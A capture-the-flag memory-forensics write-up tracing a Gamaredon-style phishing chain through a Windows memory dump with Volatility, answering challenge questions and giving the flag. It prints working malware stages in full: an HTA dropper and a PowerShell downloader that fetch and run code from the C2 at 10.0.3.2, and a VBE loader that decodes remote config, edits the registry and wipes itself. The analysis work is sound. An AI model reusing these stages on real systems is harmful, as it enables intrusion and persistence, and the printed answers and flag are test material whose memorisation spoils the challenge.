## Nitecorp
> A counter intelligence analyst's workstation was isolated after an unexpected upload to a lab staging server; the analyst claims to have noticed nothing except an ordinary looking security update email...

### 1. What was the email address of the target victim?

* On running pslist, we can see numerous thunderbird processes. We then look specifically for the inbox file, 
```
❯ vol3 -f Nitecorp.raw windows.filescan | grep -i Inbox
0x8c08507223f0.0\Users\Vnutri\AppData\Roaming\Thunderbird\Profiles\u12v23re.default-release\Mail\pop.gmail.com\Inbox
```
* On dumping and reading, 
```
From: Nitecorp <nitecorp3@gmail.com>
Date: Sat, 5 Dec 2026 17:23:26 +0530
X-Gm-Features: Aa3M54pLgaqQKgQJD5_wf8qBep7FYNV--qZBok-MepSW39SEU8vb7D4t2Qkojw8
Message-ID: <CA+pU99+0_KJ7XSPzNCvkwCi=NY2BdtxGmXi=qoOg5TriRbhzRA@mail.gmail.com>
Subject: Urgent Security Update
To: "vnutri94@gmail.com" <vnutri94@gmail.com>
Content-Type: multipart/mixed; boundary="000000000000e33d4d0661e1a4cd"

--000000000000e33d4d0661e1a4cd
Content-Type: multipart/alternative; boundary="000000000000e33d490661e1a4cb"

--000000000000e33d490661e1a4cb
Content-Type: text/plain; charset="UTF-8"

IT Security has published a critical endpoint update. The attached bulletin
explains the exposure; the update will apply automatically at your next
sign-in. Please review it before the end of the day.

--000000000000e33d490661e1a4cb
Content-Type: text/html; charset="UTF-8"

<div dir="ltr">IT Security has published a critical endpoint update. The attached bulletin explains the exposure; the update will apply automatically at your next sign-in. Please review it before the end of the day.</div>

--000000000000e33d490661e1a4cb--
--000000000000e33d4d0661e1a4cd
Content-Type: application/x-compressed; name="Security_Update.rar"
Content-Disposition: attachment; filename="Security_Update.rar"
Content-Transfer-Encoding: base64
```

* This gives us email of the victim `vnutri94@gmail.com`, and leads us to the attachment `Security_Update.rar` 

### 2. What was the CVE used to infiltrate the system?

* We now look for the security update rar file referenced in the email 
```
❯ vol3 -f Nitecorp.raw windows.filescan | grep -i Security_Update
0x8c084ef8be70.0\Users\Vnutri\Downloads\Security_Update.rar
0x8c084f4c2c40  \Users\Vnutri\Downloads\Security_Update.rar
0x8c085190fb10  \Users\Vnutri\Downloads\Security_Update.rar
```

* On dumping and extracting we can only see its contents to be only `Security_Bulletin.pdf` with no other signs of malware, which means the CVE used could possibily be a winrar vulnerability. One of the ways to identify this is by simply extracting using WinRAR to get the error message:
```
! Cannot create C:\..\Security_Update\Security_Bulletin.pdf:..\..\..\..\..\..\..\..\Users\Vnutri\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\NetworkDiagnosticsHandler.hta
  The filename, directory name, or volume label syntax is incorrect.
  ```
* As we can see, a path traversal vulnerability is being exploited by leveraging Alternate Data streams (ADS). This is [CVE-2025-8088](https://cloud.google.com/blog/topics/threat-intelligence/exploiting-critical-winrar-vulnerability):
* This dumps the file `NetworkDiagnosticsHandler.hta` into the Startup directory to achieve persistence. 
    
# 3. What is the IP for the attackers initial C2 server?

* Now we look for and dump the `NetworkDiagnosticsHandler.hta` file we saw earlier. This gives us:
```
<html>
<head>
<meta charset="utf-8">
<title>Security Update Assistant</title>
<HTA:APPLICATION
  ID="oHTA"
  APPLICATIONNAME="Security Update Assistant"
  BORDER="none"
  CAPTION="no"
  SHOWINTASKBAR="no"
  SINGLEINSTANCE="yes"
  SYSMENU="no"
  WINDOWSTATE="minimize"
</head>
<body>
<script language="VBScript">
  Dim sh, fso, x, st, p, u, selfPath, holdSelf, holdPayload, selfData, payloadData
  Set sh  = CreateObject("WScript.Shell")
  Set fso = CreateObject("Scripting.FileSystemObject")
  Randomize
  p = sh.ExpandEnvironmentStrings("%TEMP%") & "\~DF" & Hex(Int(Rnd() * 65535)) & ".dat"
  u = "http://10.0.3.2:8080/functions/v1/security-update/" & _
      "02.12.2026/update/capture.pdf"
  On Error Resume Next
  selfPath = sh.ExpandEnvironmentStrings("%APPDATA%") & _
             "\Microsoft\Windows\Start Menu\Programs\Startup\NetworkDiagnosticsHandler.hta"
  Set holdSelf = fso.OpenTextFile(selfPath, 1, False)
  If Err.Number = 0 Then selfData = holdSelf.ReadAll
  Err.Clear
  Set x = CreateObject("MSXML2.ServerXMLHTTP.6.0")
  x.setTimeouts 5000, 5000, 8000, 8000
  x.Open "GET", u, False
  x.Send
  If Err.Number = 0 And x.Status = 200 Then
    Set st = fso.CreateTextFile(p, True)
    st.Write x.responseText
    st.Close
    Set holdPayload = fso.OpenTextFile(p, 1, False)
    If Err.Number = 0 Then payloadData = holdPayload.ReadAll
    Err.Clear
    sh.Run "mshta.exe " & Chr(34) & p & Chr(34), 0, False
  End If
  Err.Clear
  On Error GoTo 0
</script>
</body>
</html>
```

* On analyzing, we can see that is a dropper designed to download a second stage payload:

```
  p = sh.ExpandEnvironmentStrings("%TEMP%") & "\~DF" & Hex(Int(Rnd() * 65535)) & ".dat"
  u = "http://10.0.3.2:8080/functions/v1/security-update/" & _
      "02.12.2026/update/capture.pdf"
```

* From this we can identify the attacker C2 server to be `10.0.3.2:8080`.  

# 4. What is the victims internal IP? 

* Through `windows.netscan`, we can find:
```
0x8c084f785870  TCPv4   10.0.3.15       50667   10.0.3.2        8080    ESTABLISHED     372     mshta.exe       2026-12-07 18:06:05.000000 UTC
0x8c084f8c1a20  TCPv4   10.0.3.15       50759   10.0.3.2        9100    ESTABLISHED     5980    cscript.exe     2026-12-07 18:06:36.000000 UTC
```

* Giving us the victim IP to be `10.0.3.15`
* In addition to the victim IP, here we can also see the attacker C2 communicating with the victim through different programs used in the chain.

# 5. List the files executed by the process chain from Startup to Loader 
Format: `FileName1.xxx_FileName2.xxx_Filename3.xxx`

* From the hta file we dumped earlier, we can see that the next stage is a file starting with the `~DF` prefix
* So we go ahead and look for it:
```
❯ vol3 -f Nitecorp.raw windows.filescan | grep -i "~DF"
0x8c084ded68b0.0\Users\Vnutri\AppData\Local\Temp\~DF4B00.dat
```
* On dumping, we see that it is a VBScript file that executes an encoded powershell command:
```
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>Security Update Assistant</title>
<HTA:APPLICATION
  ID="oND"
  APPLICATIONNAME="Security Update Assistant Service"
  BORDER="none"
  CAPTION="no"
  SHOWINTASKBAR="no"
  SINGLEINSTANCE="no"
  SYSMENU="no"
  WINDOWSTATE="minimize"
/>
</head>
<body>
<script language="VBScript">
  Dim sh, cmd
  Set sh = CreateObject("WScript.Shell")
  cmd = "powershell.exe -nop -w hidden -enc JABrACAAPQAgACcASgBFAFYAeQBjAG0AOQB5AFEAVwBOADAAYQBXADkAdQBVAEgASgBsAFoAbQBWAHkAWgBXADUAagBaAFMAQQA5AEkAQwBkAFQAYQBXAHgAbABiAG4AUgBzAGUAVQBOAHYAYgBuAFIAcABiAG4AVgBsAEoAdwBvAGsAZABTAEEAOQBJAEMAZwBpAGUAegBCADkATwBpADgAdgBlAHoARgA5AE8AbgBzAHkAZgBTADkANwBNADMAMABpAEkAQwAxAG0ASQBDAEoAbwBkAEgAUgB3AEkAaQB3AGkATQBUAEEAdQBNAEMANAB6AEwAagBJAGkATABDAEkANQBNAEQAQQB3AEkAaQB3AGkAWQAyAEYAagBhAEcAVQB2AE8AVwBZAHkAWQB5ADkAcwBiADIARgBrAFoAWABJAHUAWgBHAEkAaQBLAFEAbwBrAGMAQwBBADkASQBGAHQASgBUAHkANQBRAFkAWABSAG8AWABUAG8ANgBRADIAOQB0AFkAbQBsAHUAWgBTAGcAawBaAFcANQAyAE8AbABSAEYAVABWAEEAcwBJAEMAZwBpAFoAMwBzAHcATwBsAGgAOQBMAG0AUgBpAEkAaQBBAHQAWgBpAEEAbwBSADIAVgAwAEwAVgBKAGgAYgBtAFIAdgBiAFMAQQB0AFQAVwBGADQAYQBXADEAMQBiAFMAQQAyAE4AVABVAHoATgBTAGsAcABLAFEAbwBrAGQAeQBBADkASQBFADUAbABkAHkAMQBQAFkAbQBwAGwAWQAzAFEAZwBUAG0AVgAwAEwAbABkAGwAWQBrAE4AcwBhAFcAVgB1AGQAQQBvAGsAZAB5ADUARQBiADMAZAB1AGIARwA5AGgAWgBFAFoAcABiAEcAVQBvAEoASABVAHMASQBDAFIAdwBLAFEAcABKAGIAbgBaAHYAYQAyAFUAdABSAFgAaAB3AGMAbQBWAHoAYwAyAGwAdgBiAGkAQQBvAEkAbQBOAHoAWQAzAEoAcABjAEgAUQB1AFoAWABoAGwASQBDADgAdgBiAG0AOQBzAGIAMgBkAHYASQBDADgAdgBSAFQAcAAyAFkAbgBOAGoAYwBtAGwAdwBkAEMANQBsAGIAbQBOAHYAWgBHAFUAZwBZAEMASgA3AE0ASAAxAGcASQBpAEkAZwBMAFcAWQBnAEoASABBAHAAQwBnAD0APQAnAAoASQBuAHYAbwBrAGUALQBFAHgAcAByAGUAcwBzAGkAbwBuACAAKABbAFQAZQB4AHQALgBFAG4AYwBvAGQAaQBuAGcAXQA6ADoAVQBUAEYAOAAuAEcAZQB0AFMAdAByAGkAbgBnACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAkAGsAKQApACkACgA="
  sh.Run cmd, 0, False
</script>
</body>
</html>
```
* `windows.cmdline` will also show us the same command being executed by powershell. We can decode the different layers using Cyberchef (base64 decode + Decode text (UTF-16LE) to come across: 
```
$ErrorActionPreference = 'SilentlyContinue'
$u = ("{0}://{1}:{2}/{3}" -f "http","10.0.3.2","9000","cache/9f2c/loader.db")
$p = [IO.Path]::GetTmpFileName()
$key = Get-Random -MaxValue 65535
$w = New-Object Net.WebClient
$w.DownloadFile($u, $p)
Invoke-Expression ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($k)))
```

* This is another download script that shows us that the next file on the chain is the loader, saved under a random name under `Temp\g{XXXX}.db`.
* The entire chain can also be sequentially confirmed to be following the order we found using pstree:
`NetworkDiagnosticsHandler.hta_~DF4B00.dat_g5606.db`

# 6. What is the value of the key used by the loader?

* On looking for the loader, we find that its not present using filescan. However, if we analyze using `windows.cmdline` we find evidence of it being executed using `cscript.exe`
```
5980 cscript.exe     "C:\Windows\system32\cscript.exe" //nologo //E:vbscript.encode C:\Users\Vnutri\AppData\Local\Temp\g5606.db
```
* This means the VBScript file must exist and get decoded in cscript memory. Since we know the file is vbscript encoded from the above cmdline output, we can dump and scrape for the magic bytes `(#@~^)`, `(^#~@)` always present at the start and end as a result of vbscript encoding
```
vol3 -f Nitecorp.raw windows.memmap --pid 5980 --dump
❯ python3 - <<'PY'
d = open('pid.5980.dmp','rb').read()
s = d.find('#@~^'.encode('utf-16le'))
e = d.find('^#~@'.encode('utf-16le'), s)
print('start', hex(s), 'end', hex(e), 'bytes', e+8-s)
open('loader.vbe','wb').write(d[s:e+8].decode('utf-16le').encode('latin1'))
PY
start 0x148560 end 0x1490ba bytes 2914
```
* Now the script carved from these offsets can be decoded using a vbe decoder such as https://github.com/JohnHammond/vbe-decoder, to get yet another exfilitration script of the attack chain:
```
Option Explicit
Dim sh, fso, rar, h, url, x, c, cfg, i, o, doc, node, st, vf
Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

rar = sh.ExpandEnvironmentStrings("%USERPROFILE%") & "\Downloads\Security_Update.rar"
If Not fso.FileExists(rar) Then WScript.Quit

h = "NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043"

url = "http://10.0.3.2:9000/cache/9f2c/config"
Set x = CreateObject("MSXML2.ServerXMLHTTP.6.0")
x.setTimeouts 5000, 5000, 8000, 8000
x.Open "GET", url, False
x.Send
If x.Status <> 200 Then WScript.Quit

cfg = Replace(Replace(x.responseText, vbCr, ""), vbLf, "")
o = ""
For i = 1 To Len(cfg) Step 2
  c = CLng("&H" & Mid(cfg, i, 2))
  o = o & Chr(c Xor Asc(Mid(h, ((i - 1) \ 2 Mod Len(h)) + 1, 1)))
Next

Set doc = CreateObject("MSXML2.DOMDocument.6.0")
Set node = doc.createElement("b")
node.dataType = "bin.base64"
node.Text = o
Set st = CreateObject("ADODB.Stream")
st.Type = 1
st.Open
st.Write node.nodeTypedValue
st.Position = 0
st.Type = 2
st.Charset = "windows-1252"
o = st.ReadText
st.Close

sh.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths\url1", url, "REG_SZ"

' The VBE on disk is no longer needed once the engine has it in memory.
' Overwrite the cached copy, remove it, then stay resident so the loader
' is only recoverable from this process image.
On Error Resume Next
Set vf = fso.OpenTextFile(WScript.ScriptFullName, 2, False)
vf.Write String(4096, Chr(0))
vf.Close
fso.DeleteFile WScript.ScriptFullName, True
Err.Clear
On Error GoTo 0

ExecuteGlobal o
WScript.Sleep 3600000
```
* Here we can find the loader key to be `NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043`.


# 7. What was the URL value used in the collector script and the registry value for TypedPaths\url2? 
> Format: collectorurl_url2 

* Since the above script is also run by cscript.exe, we can grep for the known C2 address using `strings -a -el pid.5980.dmp | grep "10.0.3.2"` to find the upload link: `http://10.0.3.2:9100/upload/8t7c1rp6` 

* On analyzing the previous script, we can also see registry modifications using the url value. If we look for the same in cscript memory:
```
IFileSystem3.FileExists("C:\Users\Vnutri\AppData\Local\Google\Chrome\User Data\Defaulte("HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths\url1");
IWshShell3.RegDelete("HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths\url2");
```
* However if we run `windows.registry.printkey` it comes up empty, since the urls were deleted. So we then look for any reg files that existed in the system:
```
❯ vol3 -f Nitecorp.raw windows.filescan | grep -iE '\.reg$'
0x8c08507333d0.0\Users\Vnutri\AppData\Local\Temp\DEFAULT_SAVED.REG
```
* On dumping and reading, we come across our final answer: 
```
��Windows Registry Editor Version 5.00

[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths]
"url1"="http://10.0.3.2:9000/cache/9f2c/config"
"url2"="http://10.0.3.2:9001/static-cdn-9f2c"
```
Giving us the url2 as `http://10.0.3.2:9001/static-cdn-9f2c`

# Flag

* `nite{unv31l3d_th3_m4try0shk4}`

## References

* This challenge was inspired by a real attack chain used by the cyberespionage Gamaredon APT group. Make sure to check this [blog series](https://www.sekoia.com/blog/fsbs-matryoshka-1-3-gamaredons-gifts-that-keeps-unpacking-gammaphish-and-gammaworm) if you're interested in seeing how the chain really unfolds. 
